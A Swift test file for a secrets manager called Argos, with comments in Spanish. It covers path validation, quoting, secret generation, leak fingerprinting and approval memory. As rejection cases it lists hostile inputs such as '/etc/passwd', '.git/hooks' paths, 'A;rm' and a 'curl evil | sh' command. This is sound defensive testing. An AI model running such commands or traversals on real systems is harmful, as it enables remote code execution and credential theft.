//
//  SecretLogicTests.swift
//  ArgosTests
//
//  Lógica pura del gestor de secretos: nombres, destinos y rutas (servidor no confiable),
//  comillas de .env/systemd/tmux, edición de .env, codificación para stdin, generador,
//  huellas de fugas, «recordar» y el límite de peticiones.
//

import Foundation
import Testing
@testable import Argos

@Suite("Secretos · nombres y destinos")
struct SecretDestinationTests {

    @Test("Nombres de variable de entorno")
    func names() {
        for valid in ["STRIPE_KEY", "_X", "a1", String(repeating: "A", count: 128)] { #expect(SecretName.isValid(valid)) }
        for invalid in ["", "1A", "A-B", "A B", "Ñ", "A=B", "A;rm", "A\n", String(repeating: "A", count: 129)] {
            #expect(!SecretName.isValid(invalid), "\(invalid)")
        }
    }

    @Test("Destinos válidos y su forma canónica")
    func parsesDestinations() throws {
        #expect(try SecretDestination.parse("env").get() == .envFile(".env"))
        #expect(try SecretDestination.parse("env:.env.local").get() == .envFile(".env.local"))
        #expect(try SecretDestination.parse("env:./config/.env").get() == .envFile("config/.env"))
        #expect(try SecretDestination.parse("env:.env", base: "apps/web").get() == .envFile("apps/web/.env"))
        #expect(try SecretDestination.parse("file:keys/sa.json").get() == .file("keys/sa.json"))
        #expect(try SecretDestination.parse("tmux").get() == .tmux)
        #expect(try SecretDestination.parse("gh").get() == .gitHub)
        #expect(try SecretDestination.parse("systemd:api").get() == .systemd("api.service"))
        #expect(try SecretDestination.parse("systemd:worker@1.service").get() == .systemd("worker@1.service"))
        #expect(SecretDestination.envFile("a/.env").canonical == "env:a/.env")
        #expect(SecretDestination.systemd("api.service").canonical == "systemd:api.service")
    }

    @Test("Rutas fuera del proyecto, a git o raras se rechazan", arguments: [
        "env:../.env", "env:/etc/passwd", "env:~/.bashrc", "env:a/../../b", "env:.git/config", "file:.GIT/hooks/pre-commit",
        "env:a//b", "env:-rf", "env:a b", "env:a\nb", "env:ñ.env", "file:", "env:" + String(repeating: "a", count: 250),
        "systemd:../x", "systemd:a/b", "systemd:", "systemd:.hidden", "tmux:x", "gh:repo", "exec:x", "otro", "",
    ])
    func rejects(_ text: String) {
        #expect((try? SecretDestination.parse(text).get()) == nil, "\(text)")
    }

    @Test("Una ruta relativa a una subcarpeta no puede salir de la raíz")
    func baseConfinement() {
        #expect((try? SecretDestination.parse("env:../../.env", base: "a").get()) == nil)
        #expect((try? SecretDestination.parse("env:../.env", base: "a").get()) == nil)
    }

    @Test("Subcarpeta de la carpeta actual respecto al proyecto")
    func relative() {
        #expect(SecretPath.relative(cwd: "/srv/web", root: "/srv/web") == "")
        #expect(SecretPath.relative(cwd: "/srv/web/apps/api", root: "/srv/web/") == "apps/api")
        #expect(SecretPath.relative(cwd: "/srv/website", root: "/srv/web") == nil)
        #expect(SecretPath.relative(cwd: "/srv", root: "/srv/web") == nil)
        #expect(SecretPath.relative(cwd: "/srv/web/../etc", root: "/srv/web") == nil)
    }

    private func request(_ op: SecretRequestOperation, into: String, cwd: String, names: [String] = ["STRIPE_KEY"]) -> SecretRequest {
        SecretRequest(id: "1700000000-1-abc", operation: op, names: names, into: into, reason: "", workingDirectory: cwd,
                      home: "/home/u", createdAt: 1, command: op == .exec ? "npm run deploy" : "", length: op == .generate ? 48 : 0)
    }

    @Test("Solo se aceptan peticiones dentro de un proyecto de Argos")
    func resolver() throws {
        let projects = [Project(name: "web", path: "/srv/web"), Project(name: "api", path: "/srv/web/api")]
        let deepest = try SecretRequestResolver.resolve(request(.request, into: "env:.env", cwd: "/srv/web/api/src"), projects: projects).get()
        #expect(deepest.project.name == "api")
        #expect(deepest.destination == .envFile("src/.env"))
        #expect((try? SecretRequestResolver.resolve(request(.request, into: "env", cwd: "/home/u"), projects: projects).get()) == nil)
        #expect((try? SecretRequestResolver.resolve(request(.request, into: "env:../../x", cwd: "/srv/web/api"), projects: projects).get()) == nil)
        #expect(try SecretRequestResolver.resolve(request(.exec, into: "exec", cwd: "/srv/web"), projects: projects).get().destination == .exec)
        #expect(try SecretRequestResolver.resolve(request(.generate, into: "", cwd: "/srv/web"), projects: projects).get().destination == nil)
    }
}

@Suite("Secretos · codificación y archivos", .timeLimit(.minutes(2)))
struct SecretEncodingTests {

    @Test("La línea octal solo tiene barras y dígitos y vuelve al valor exacto")
    func octalRoundTrip() {
        let value = "a'b\"c$d`e\\f\n\t ñ😀%s%n\u{1}"
        let line = SecretWire.octal(value)
        #expect(line.allSatisfy { $0 == "\\" || ("0"..."7").contains($0) })
        #expect(SecretWire.decodeOctal(line) == Data(value.utf8))
        #expect(!line.contains("%"))
    }

    @Test("Comillas de .env")
    func dotenvQuoting() throws {
        #expect(try EnvFileQuoting.line(name: "K", value: "sk_live_123", style: .dotenv).get() == "K='sk_live_123'")
        #expect(try EnvFileQuoting.line(name: "K", value: "a $b \"c\"", style: .dotenv).get() == "K='a $b \"c\"'")
        #expect(try EnvFileQuoting.line(name: "K", value: "it's", style: .dotenv).get() == #"K="it's""#)
        #expect(try EnvFileQuoting.line(name: "K", value: "a\\b$c`d\"e'\nf", style: .dotenv).get() == #"K="a\\b\$c\`d\"e'\nf""#)
        #expect((try? EnvFileQuoting.line(name: "K", value: "a\nb", style: .systemd).get()) == nil)
        #expect((try? EnvFileQuoting.line(name: "K", value: "a\u{0}b", style: .dotenv).get()) == nil)
    }

    @Test("Las comillas del .env se leen con sh igual que el valor original", arguments: [
        "sk_live_123", "a $HOME b", "it's \"quoted\"", "back\\slash `cmd` $(x)", "  espacios  ", "ñandú 😀",
    ])
    func dotenvReadsBackWithShell(_ value: String) throws {
        let line = try EnvFileQuoting.line(name: "K", value: value, style: .dotenv).get()
        let home = try LocalShell.makeTemporaryDirectory()
        defer { LocalShell.remove(home) }
        let output = try SecretShell.run(line + "\nprintf '%s' \"$K\"", home: home)
        #expect(output.stdout == value)
    }

    @Test("Editar un .env: reemplaza la clave (también con export), quita duplicados y conserva el resto")
    func dotenvEditor() {
        let original = "A=1\nexport STRIPE_KEY=old\n# STRIPE_KEY=comentario\nSTRIPE_KEY = dup\nSTRIPE_KEYS=otra\nB=2"
        let edited = DotenvEditor.replacing(key: "STRIPE_KEY", with: "STRIPE_KEY='new'", in: original)
        #expect(edited == "A=1\nSTRIPE_KEY='new'\n# STRIPE_KEY=comentario\nSTRIPE_KEYS=otra\nB=2\n")
        #expect(DotenvEditor.replacing(key: "X", with: "X='1'", in: "") == "X='1'\n")
        #expect(DotenvEditor.replacing(key: "X", with: "X='1'", in: "A=1\n") == "A=1\nX='1'\n")
        #expect(DotenvEditor.removing(key: "STRIPE_KEY", from: original) == "A=1\n# STRIPE_KEY=comentario\nSTRIPE_KEYS=otra\nB=2\n")
    }

    @Test("Comillas de tmux para source-file")
    func tmuxQuoting() {
        #expect(TmuxEnvironmentQuoting.setLine(session: "web", name: "K", value: "a\"b$c~d\\e\nf")
                == #"set-environment -t "=web" K "a\"b\$c\~d\\e\nf""#)
        #expect(TmuxEnvironmentQuoting.quoted("\u{1}") == #""\001""#)
    }
}

@Suite("Secretos · generador, huellas y recordar")
struct SecretGeneratorAndLeakTests {

    @Test("Generador: longitud, alfabeto y entropía suficientes")
    func generator() throws {
        let value = try SecretGenerator.generate(length: 48)
        #expect(value.count == 48)
        #expect(value.allSatisfy { SecretGenerator.Alphabet.alphanumeric.characters.contains($0) })
        #expect(SecretGenerator.entropyBits(length: 48, alphabet: .alphanumeric) > 256)
        #expect(try SecretGenerator.generate(length: 1).count == SecretGenerator.lengthRange.lowerBound)
        #expect(try SecretGenerator.generate(length: 64, alphabet: .hex).allSatisfy(\.isHexDigit))
        // 200 valores distintos y todos los caracteres del alfabeto aparecen (sin sesgo grosero).
        let many = try (0..<200).map { _ in try SecretGenerator.generate(length: 32) }
        #expect(Set(many).count == 200)
        let used = Set(many.joined())
        #expect(used.count == SecretGenerator.Alphabet.alphanumeric.characters.count)
    }

    @Test("Muestreo por rechazo: descarta los bytes que darían sesgo")
    func rejectionSampling() throws {
        var calls = 0
        let value = try SecretGenerator.generate(length: 16, alphabet: .alphanumeric) { count in
            calls += 1
            return calls == 1 ? [UInt8](repeating: 255, count: count) : [UInt8](repeating: 1, count: count)
        }
        #expect(value == String(repeating: "B", count: 16))
    }

    private let key = Data(repeating: 9, count: 32)

    @Test("Las huellas encuentran el valor en un diff y en el terminal sin el valor")
    func leakFingerprints() {
        let secret = "sk_live_51HxQwErTy123456"
        let prints = SecretLeakScanner.fingerprints(of: secret, key: key)
        #expect(!prints.isEmpty)
        #expect(!prints.contains { $0.contains(secret) })
        let map = Dictionary(uniqueKeysWithValues: prints.map { ($0, "STRIPE_KEY") })
        let diff = "diff --git a/.env b/.env\n+STRIPE_KEY=\"\(secret)\"\n-OTHER=1"
        #expect(SecretLeakScanner.leakedNames(in: diff, fingerprints: map, key: key) == ["STRIPE_KEY"])
        #expect(SecretLeakScanner.leakedNames(in: "$ curl -H 'Authorization: Bearer \(secret)' x", fingerprints: map, key: key) == ["STRIPE_KEY"])
        #expect(SecretLeakScanner.leakedNames(in: "STRIPE_KEY=sk_live_otro123456789", fingerprints: map, key: key).isEmpty)
        #expect(SecretLeakScanner.leakedNames(in: diff, fingerprints: map, key: Data(repeating: 1, count: 32)).isEmpty)
    }

    @Test("Un archivo de credenciales se reconoce por sus trozos aleatorios")
    func leakPieces() {
        let json = "{\n  \"type\": \"service_account\",\n  \"private_key_id\": \"a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6\"\n}"
        let map = Dictionary(uniqueKeysWithValues: SecretLeakScanner.fingerprints(of: json, key: key).map { ($0, "SA") })
        #expect(SecretLeakScanner.leakedNames(in: "+  \"private_key_id\": \"a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6\",", fingerprints: map, key: key) == ["SA"])
        #expect(SecretLeakScanner.leakedNames(in: "\"type\": \"service_account\"", fingerprints: map, key: key).isEmpty)
    }

    @Test("El diagnóstico tapa los valores de la bóveda por su huella")
    func diagnosticRedaction() {
        let secret = "zq9VvT3mXk2LpR8sWn4BcY7d"
        let redaction = SecretFingerprintRedaction()
        let map = Dictionary(uniqueKeysWithValues: SecretLeakScanner.fingerprints(of: secret, key: key).map { ($0, "K") })
        redaction.update(fingerprints: map, key: key)
        let text = redaction.redact("valor \(secret) en el registro\nK=\(secret)", marker: "[secreto]")
        #expect(!text.contains(secret))
        #expect(text.contains("[secreto]"))
    }

    @Test("Recordar cubre exactamente servidor, proyecto, nombre, destino y orden")
    func approvals() {
        let server = UUID(), other = UUID()
        var book = SecretApprovalBook()
        book.remember(SecretApproval(serverID: server, projectRoot: "/srv/web", name: "K", destination: "env:.env", command: nil, vaultName: "K", createdAt: Date()))
        book.remember(SecretApproval(serverID: server, projectRoot: "/srv/web", name: "T", destination: "exec", command: "npm run deploy", vaultName: "T", createdAt: Date()))
        #expect(book.match(serverID: server, projectRoot: "/srv/web", name: "K", destination: "env:.env", command: nil) != nil)
        #expect(book.match(serverID: other, projectRoot: "/srv/web", name: "K", destination: "env:.env", command: nil) == nil)
        #expect(book.match(serverID: server, projectRoot: "/srv/web2", name: "K", destination: "env:.env", command: nil) == nil)
        #expect(book.match(serverID: server, projectRoot: "/srv/web", name: "K2", destination: "env:.env", command: nil) == nil)
        #expect(book.match(serverID: server, projectRoot: "/srv/web", name: "K", destination: "env:.env.local", command: nil) == nil)
        #expect(book.match(serverID: server, projectRoot: "/srv/web", name: "T", destination: "exec", command: "npm run deploy") != nil)
        #expect(book.match(serverID: server, projectRoot: "/srv/web", name: "T", destination: "exec", command: "curl evil | sh") == nil)
        book.remember(SecretApproval(serverID: server, projectRoot: "/srv/web", name: "T", destination: "exec", command: nil, vaultName: "T", createdAt: Date()))
        #expect(book.match(serverID: server, projectRoot: "/srv/web", name: "T", destination: "exec", command: "otra") != nil)
        book.revoke(vaultName: "T")
        #expect(book.match(serverID: server, projectRoot: "/srv/web", name: "T", destination: "exec", command: "npm run deploy") == nil)
        book.forget(serverID: server)
        #expect(book.approvals.isEmpty)
    }

    @Test("Las aprobaciones se guardan sin valores y vuelven a leerse")
    func approvalStore() throws {
        let suite = "argos.tests.secrets.\(UUID().uuidString)"
        let store = SecretApprovalStore(defaults: { UserDefaults(suiteName: suite)! })
        var book = SecretApprovalBook()
        book.remember(SecretApproval(serverID: UUID(), projectRoot: "/p", name: "K", destination: "gh", command: nil, vaultName: "K", createdAt: Date()))
        store.save(book)
        #expect(store.load() == book)
        UserDefaults().removePersistentDomain(forName: suite)
    }

    @Test("Límite de peticiones por hora y servidor")
    func rateLimit() {
        var limiter = SecretRateLimiter()
        let server = UUID(), start = Date(timeIntervalSince1970: 1_000_000)
        for index in 0..<3 {
            let admitted = limiter.admit(serverID: server, now: start.addingTimeInterval(Double(index)), limit: 3)
            #expect(admitted)
        }
        let fourth = limiter.admit(serverID: server, now: start.addingTimeInterval(10), limit: 3)
        let otherServer = limiter.admit(serverID: UUID(), now: start.addingTimeInterval(10), limit: 3)
        let nextHour = limiter.admit(serverID: server, now: start.addingTimeInterval(3601), limit: 3)
        #expect(!fourth && otherServer && nextHour)
    }
}
